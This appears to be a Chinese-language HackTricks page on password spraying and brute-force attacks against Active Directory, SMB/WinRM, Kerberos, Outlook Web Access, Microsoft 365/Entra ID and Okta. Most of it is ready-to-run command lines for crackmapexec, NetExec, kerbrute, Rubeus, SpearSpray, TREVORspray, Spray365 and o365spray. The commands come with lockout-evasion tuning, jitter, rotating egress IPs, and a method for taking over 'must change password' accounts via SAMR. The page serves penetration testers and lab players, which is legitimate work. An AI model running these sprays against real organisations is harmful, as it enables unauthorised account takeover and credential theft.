# <span class="translation-source-anchor" id="password-spraying--brute-force"></span>密码喷洒 / 暴力破解

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="password-spraying"></span>**密码喷洒**

找到多个**有效用户名**后，你可以针对发现的每个用户尝试最**常见的密码**（请注意环境中的密码策略）。\
**默认情况下**，**密码**的**最小** **长度**为 **7**。

常见用户名列表也可能有用：[https://github.com/insidetrust/statistically-likely-usernames](https://github.com/insidetrust/statistically-likely-usernames)

请注意，如果你尝试多个错误密码（默认超过 10 次），**可能会锁定某些账户**。

### <span class="translation-source-anchor" id="get-password-policy"></span>获取密码策略

如果你有某个用户的凭据，或以域用户身份获得了 shell，你可以**通过以下方式获取密码策略**：

```bash
# From Linux
crackmapexec <IP> -u 'user' -p 'password' --pass-pol

enum4linux -u 'username' -p 'password' -P <IP>

rpcclient -U "" -N 10.10.10.10;
rpcclient $>querydominfo

ldapsearch -h 10.10.10.10 -x -b "DC=DOMAIN_NAME,DC=LOCAL" -s sub "*" | grep -m 1 -B 10 pwdHistoryLength

# From Windows
net accounts

(Get-DomainPolicy)."SystemAccess" #From powerview
```

### <span class="translation-source-anchor" id="从-linux或全部进行利用"></span><span class="translation-source-anchor" id="exploitation-from-linux-or-all"></span>从 Linux（或所有平台）进行利用

- 使用 **crackmapexec：**

```bash
crackmapexec smb <IP> -u users.txt -p passwords.txt
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

- 使用 **NetExec（CME 的继任者）** 针对 SMB/WinRM 进行定向、低噪声密码喷洒：

```bash
# Optional: generate a hosts entry to ensure Kerberos FQDN resolution
netexec smb <DC_IP> --generate-hosts-file hosts && cat hosts /etc/hosts | sudo sponge /etc/hosts

# Spray a single candidate password against harvested users over SMB
netexec smb <DC_FQDN> -u users.txt -p 'Password123!' \
  --continue-on-success --no-bruteforce --shares

# Validate a hit over WinRM (or use SMB exec methods)
netexec winrm <DC_FQDN> -u <username> -p 'Password123!' -x "whoami"

# Tip: sync your clock before Kerberos-based auth to avoid skew issues
sudo ntpdate <DC_FQDN>
```

- 使用 [**kerbrute**](https://github.com/ropnop/kerbrute)（Go）

```bash
# Password Spraying
./kerbrute_linux_amd64 passwordspray -d lab.ropnop.com [--dc 10.10.10.10] domain_users.txt Password123
# Brute-Force
./kerbrute_linux_amd64 bruteuser -d lab.ropnop.com [--dc 10.10.10.10] passwords.lst thoffman
```

- [**spray**](https://github.com/Greenwolf/Spray) _**（你可以指定尝试次数以避免账户锁定）：**_<sup>[[3]](#references)</sup>

```bash
spray.sh -smb <targetIP> <usernameList> <passwordList> <AttemptsPerLockoutPeriod> <LockoutPeriodInMinutes> <DOMAIN>
```

- 使用 [**kerbrute**](https://github.com/TarlogicSecurity/kerbrute)（Python）——不推荐，有时无法正常工作<sup>[[2]](#references)</sup>

```bash
python kerbrute.py -domain jurassic.park -users users.txt -passwords passwords.txt -outputfile jurassic_passwords.txt
python kerbrute.py -domain jurassic.park -users users.txt -password Password123 -outputfile jurassic_passwords.txt
```

- 使用 **Metasploit** 的 `scanner/smb/smb_login` 模块：

![密码喷洒 - 暴力破解：使用 Metasploit 的 scanner/smb/smb login 模块](<../../images/image (745).png>)

- 使用 **rpcclient**：<sup>[[6]](#references)</sup>

```bash
# https://www.blackhillsinfosec.com/password-spraying-other-fun-with-rpcclient/
for u in $(cat users.txt); do
    rpcclient -U "$u%Welcome1" -c "getusername;quit" 10.10.10.10 | grep Authority;
done
```

#### <span class="translation-source-anchor" id="from-windows"></span>从 Windows

- 使用带有 brute 模块的 [Rubeus](https://github.com/Zer1t0/Rubeus) 版本：

```bash
# with a list of users
.\Rubeus.exe brute /users:<users_file> /passwords:<passwords_file> /domain:<domain_name> /outfile:<output_file>

# check passwords for all users in current domain
.\Rubeus.exe brute /passwords:<passwords_file> /outfile:<output_file>
```

- 使用 [**Invoke-DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray/blob/master/DomainPasswordSpray.ps1)（它默认可以从域中生成用户，并获取域的密码策略，然后据此限制尝试次数）：<sup>[[4]](#references)</sup>

```bash
Invoke-DomainPasswordSpray -UserList .\users.txt -Password 123456 -Verbose
```

- 使用 [**Invoke-SprayEmptyPassword.ps1**](https://github.com/S3cur3Th1sSh1t/Creds/blob/master/PowershellScripts/Invoke-SprayEmptyPassword.ps1)

```
Invoke-SprayEmptyPassword
```

### <span class="translation-source-anchor" id="识别并接管下次登录时必须更改密码的账户samr"></span><span class="translation-source-anchor" id="identify-and-take-over-password-must-change-at-next-logon-accounts-samr"></span>识别并接管“下次登录时必须更改密码”账户（SAMR）

一种低噪声技术是喷洒一个无害/空密码，并捕获返回 STATUS_PASSWORD_MUST_CHANGE 的账户；这表示密码已被强制过期，且无需知道旧密码即可更改。<sup>[[9]](#references)[[10]](#references)</sup>

工作流程：
- 枚举用户（通过 SAMR 进行 RID 暴力枚举）以构建目标列表：

{{#ref}}
../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md
{{#endref}}

```bash
# NetExec (null/guest) + RID brute to harvest users
netexec smb <dc_fqdn> -u '' -p '' --rid-brute | awk -F'\\\\| ' '/SidTypeUser/ {print $3}' > users.txt
```

- 使用空密码进行喷洒，并在命中后继续扫描，以捕获下次登录时必须更改密码的账户：

```bash
# Will show valid, lockout, and STATUS_PASSWORD_MUST_CHANGE among results
netexec smb <DC.FQDN> -u users.txt -p '' --continue-on-success
```

- 对于每个命中项，使用 NetExec 的模块通过 SAMR 更改密码（设置为“必须更改”时无需旧密码）：

```bash
# Strong complexity to satisfy policy
env NEWPASS='P@ssw0rd!2025#' ; \
netexec smb <DC.FQDN> -u <User> -p '' -M change-password -o NEWPASS="$NEWPASS"

# Validate and retrieve domain password policy with the new creds
netexec smb <DC.FQDN> -u <User> -p "$NEWPASS" --pass-pol
```

操作说明：
- 在执行基于 Kerberos 的操作之前，请确保主机时钟与 DC 同步：`sudo ntpdate <dc_fqdn>`。
- 在某些模块（例如 RDP/WinRM）中，出现 [+] 但没有 (Pwn3d!) 表示凭据有效，但该账户没有交互式登录权限。

## <span class="translation-source-anchor" id="brute-force"></span>暴力破解

```bash
legba kerberos --target 127.0.0.1 --username admin --password wordlists/passwords.txt --kerberos-realm example.org
```

### <span class="translation-source-anchor" id="kerberos-pre-auth-spraying-with-ldap-targeting-and-pso-aware-throttling-spearspray"></span>使用 LDAP 定向和 PSO 感知型限流进行 Kerberos 预身份验证密码喷洒（SpearSpray）

基于 Kerberos 预身份验证的密码喷洒相比 SMB/NTLM/LDAP 绑定尝试产生的噪声更少，也更符合 AD 锁定策略。SpearSpray 将基于 LDAP 的目标选择、模式引擎和策略感知（域策略 + PSO + badPwdCount 缓冲值）结合起来，从而精准、安全地进行密码喷洒。它还可以在 Neo4j 中标记已攻陷的主体，以便进行 BloodHound 路径分析。<sup>[[1]](#references)</sup>

关键思路：
- 使用分页和 LDAPS 支持进行 LDAP 用户发现，并可选择使用自定义 LDAP 筛选器。
- 感知域锁定策略和 PSO，并据此进行筛选，留出可配置的尝试缓冲值（阈值），避免锁定用户。
- 使用快速 gssapi 绑定验证 Kerberos 预身份验证（在 DC 上生成 4768/4771，而不是 4625）。
- 基于模式，按用户生成密码，使用姓名和根据每位用户的 pwdLastSet 推导出的时间值等变量。
- 使用线程、抖动和每秒最大请求数控制吞吐量。
- 可选集成 Neo4j，以标记 BloodHound 的已攻陷用户。

基本用法和发现：

```bash
# List available pattern variables
spearspray -l

# Basic run (LDAP bind over TCP/389)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local

# LDAPS (TCP/636)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local --ssl
```

目标定位与模式控制：

```bash
# Custom LDAP filter (e.g., target specific OU/attributes)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local \
  -q "(&(objectCategory=person)(objectClass=user)(department=IT))"

# Use separators/suffixes and an org token consumed by patterns via {separator}/{suffix}/{extra}
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -sep @-_ -suf !? -x ACME
```

隐蔽性与安全控制：

```bash
# Control concurrency, add jitter, and cap request rate
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -t 5 -j 3,5 --max-rps 10

# Leave N attempts in reserve before lockout (default threshold: 2)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -thr 2
```

Neo4j/BloodHound 数据增强：

```bash
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -nu neo4j -np bloodhound --uri bolt://localhost:7687
```

模式系统概述（patterns.txt）：

```text
# Example templates consuming per-user attributes and temporal context
{name}{separator}{year}{suffix}
{month_en}{separator}{short_year}{suffix}
{season_en}{separator}{year}{suffix}
{samaccountname}
{extra}{separator}{year}{suffix}
```

可用变量包括：
- {name}, {samaccountname}
- 根据每个用户的 pwdLastSet（或 whenCreated）获取的时间变量：{year}, {short_year}, {month_number}, {month_en}, {season_en}
- 组合辅助变量和组织令牌：{separator}, {suffix}, {extra}

操作说明：

- 优先使用 -dc 查询 PDC 模拟器，以读取最权威的 badPwdCount 和策略相关信息。
- badPwdCount 会在观察窗口结束后的下一次尝试时重置；请根据阈值和时间安排操作，以确保安全。
- Kerberos 预身份验证尝试会在 DC 遥测中显示为 4768/4771；请使用随机抖动和速率限制来融入正常流量。

> 提示：SpearSpray 的默认 LDAP 页面大小为 200；可根据需要使用 -lps 调整。

## Outlook Web Access

有多个工具可用于对 Outlook 进行密**码喷洒**。

- 使用 [MSF Owa_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_login/)
- 使用 [MSF Owa_ews_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_ews_login/)
- 使用 [Ruler](https://github.com/sensepost/ruler)（可靠！）<sup>[[5]](#references)</sup>
- 使用 [DomainPasswordSpray](https://github.com/dafthack/DomainPasswordSpray)（PowerShell）
- 使用 [MailSniper](https://github.com/dafthack/MailSniper)（PowerShell）

要使用这些工具中的任何一个，你都需要一个用户列表，以及一个密码或一小组用于喷洒的密码。

```bash
./ruler-linux64 --domain reel2.htb -k brute --users users.txt --passwords passwords.txt --delay 0 --verbose
    [x] Failed: larsson:Summer2020
    [x] Failed: cube0x0:Summer2020
    [x] Failed: a.admin:Summer2020
    [x] Failed: c.cube:Summer2020
    [+] Success: s.svensson:Summer2020
```

## Microsoft 365 / Entra ID

对于云端密码喷洒，首先要确认租户是**托管型**、**联合型**还是**混合型**，因为其端点和锁定行为可能与本地 AD 不同。在 Microsoft Entra 中，**智能锁定**会改变重复猜测密码消耗锁定额度的方式：<sup>[[7]](#references)</sup>

- 重复尝试**同一个错误密码**不会持续增加锁定计数器，但尝试**新的候选密码**会。
- **熟悉**和**不熟悉**的位置有**各自独立的**计数器。
- 使用**直通身份验证 (PTA)** 的租户无法利用错误密码哈希跟踪，因此应将其视为更接近传统的、对锁定敏感的目标。

在实践中，每轮喷洒**一个密码**，轮次之间留出足够的间隔，并优先选择能够在发送猜测之前发现租户实际身份验证流程的工具。

- 使用 [**TREVORspray**](https://github.com/blacklanternsecurity/TREVORspray)，你可以对租户进行侦察、发现 `token_endpoint`、针对 `msol`/`adfs`/`owa`/`okta` 进行喷洒，并通过多个出口 IP 轮换流量：

```bash
# Enumerate tenant info, autodiscover, and the token endpoint
trevorspray --recon corp.com

# Spray against the discovered token endpoint with delay/jitter
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --delay 5 --jitter 3 --lockout-delay 60

# Round-robin between multiple SSH egress points
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --ssh root@1.2.3.4 root@4.3.2.1 --delay 5
```

- 使用 [**Spray365**](https://github.com/MarkoH17/Spray365)，你可以预先构建可恢复的**执行计划**、随机排列身份验证顺序，并为每个用户设置**最短延迟**，以避免触发锁定窗口：

```bash
# Generate a plan with shuffled auth order and a per-user minimum delay
python3 spray365.py generate normal -ep plan.s365 -d corp.com \
  -u users.txt -pf passwords.txt --delay 30 -mD 1800 \
  -S -rUA

# Execute the plan and abort after observing several lockouts
python3 spray365.py spray -ep plan.s365 -l 5
```

- 使用 [**o365spray**](https://github.com/0xZDH/o365spray)，你可以验证租户、使用 `onedrive` 等模块枚举用户，并通过 `oauth2` 或 `adfs` 进行喷洒，同时确保在每个锁定窗口内**每个用户仅尝试一次**。如果你已有 FireProx API，可通过 `--proxy-url` 传入，以分散源 IP：

```bash
o365spray --validate --domain corp.com
o365spray --enum -U users.txt --domain corp.com --enum-module onedrive
o365spray --spray -U valid.txt -P passwords.txt --count 1 --lockout 15 --domain corp.com
```

近期的操作人员 TTP 也转向了**分布式云端密码喷洒**。[**TeamFiltration**](https://github.com/Flangvik/TeamFiltration) 支持设置时间窗口、打乱密码顺序、对 ADFS/M365 进行密码喷洒，以及在身份验证成功后自动窃取数据。近期的真实滥用事件还利用 **Microsoft Teams API** 枚举账户，并通过**轮换 AWS 区域**，将密码喷洒行动分散到多个来源地理区域。<sup>[[8]](#references)</sup>

## Google

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)

## Okta

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)
- [https://github.com/Rhynorater/Okta-Password-Sprayer](https://github.com/Rhynorater/Okta-Password-Sprayer)
- [https://github.com/knavesec/CredMaster](https://github.com/knavesec/CredMaster)

## <span class="translation-source-anchor" id="参考文献"></span><span class="translation-source-anchor" id="references"></span>参考资料

- [1] [SpearSpray – 利用用户情报增强 Active Directory 密码喷洒](https://github.com/sikumy/spearspray)
- [2] [TarlogicSecurity/kerbrute – 使用 Impacket 进行 Kerberos 暴力破解（Python）](https://github.com/TarlogicSecurity/kerbrute)
- [3] [Spray – 用于 Active Directory 凭据的密码喷洒工具](https://github.com/Greenwolf/Spray)
- [4] [Active Directory 密码喷洒](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/active-directory-password-spraying)
- [5] [对 Outlook Web Access 进行密码喷洒：远程 Shell](https://www.ired.team/offensive-security/initial-access/password-spraying-outlook-web-access-remote-shell)
- [6] [密码喷洒及 RPCCLIENT 的其他有趣玩法](https://www.blackhillsinfosec.com/?p=5296)
- [7] [Microsoft Entra 智能锁定](https://learn.microsoft.com/en-us/entra/identity/authentication/howto-password-smart-lockout)
- [8] [Proofpoint：攻击者发动 TeamFiltration：账户接管活动](https://www.proofpoint.com/us/blog/threat-insight/attackers-unleash-teamfiltration-account-takeover-campaign)
- [9] [HTB Sendai – 0xdf：从密码喷洒到 gMSA，再到 DA/SYSTEM](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [10] [HTB: Baby — 匿名 LDAP → 密码喷洒 → SeBackupPrivilege → 域管理员](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)

{{#include ../../banners/hacktricks-training.md}}
